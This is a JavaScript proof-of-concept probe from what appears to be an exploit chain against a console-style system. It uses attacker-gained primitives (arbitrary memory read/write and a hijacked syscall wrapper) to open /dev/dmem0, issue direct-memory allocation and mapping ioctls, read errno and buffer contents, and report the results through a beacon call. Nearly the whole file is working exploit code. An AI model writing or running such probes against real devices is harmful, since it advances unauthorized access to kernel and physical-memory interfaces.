// probe339 — dmem commands on the correct fd.
// 0xc0288011 = dmem alloc from the fd's container (returns the DMEM address,
//              RW 0x28 argument); per device_gates this is the working one.
// 0xc0208024 = registered-range map (expected EPERM via 0x80811260) - this
//              tells us whether *any* mapping command is available to us.
// R0: open /dev/dmem0
// R1: ioctl(dmem, 0xc0288011, buf0x28) -> ret + errno + buf words
// R2: ioctl(dmem, 0xc0208024, buf0x28) -> ret + errno
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
let P = 0, b1 = 0, b2 = 0;
let dfd = -1, a1 = -2, e1 = -9, a2 = -2, e2 = -9, w0 = 0, w4 = 0, w8 = 0, wc = 0;
function poc_prepare() {
  const s = '/dev/dmem0'; P = malloc(24);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i));
  write8(P + s.length, 0);
  b1 = malloc(0x40); b2 = malloc(0x40);
  for (let i = 0; i < 0x40; i++) { write8(b1 + i, 0); write8(b2 + i, 0); }
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open_dmem0' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [dfd, 0xc0288011, b1], tag: 'alloc' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: 54, address: t.syscall_wrapper, args: [dfd, 0xc0208024, b2], tag: 'map24' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { if (v[1] !== null) dfd = Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    if (v[1] !== null) a1 = Number(BigInt.asIntN(64, v[1]));
    try {
      e1 = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0);
      w0 = read_uint32(read_memory(b1, 4, 'b'), 0);
      w4 = read_uint32(read_memory(b1 + 4, 4, 'b'), 0);
      w8 = read_uint32(read_memory(b1 + 8, 4, 'b'), 0);
      wc = read_uint32(read_memory(b1 + 0xc, 4, 'b'), 0);
    } catch (x) {}
    return false;
  }
  if (v[1] !== null) a2 = Number(BigInt.asIntN(64, v[1]));
  try { e2 = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0); } catch (x) { e2 = -2; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P339', `fd=${dfd}|alloc=0x${(a1>>>0).toString(16)}/e${e1}|buf=${h(w0)},${h(w4)},${h(w8)},${h(wc)}|map24=0x${(a2>>>0).toString(16)}/e${e2}`);
}
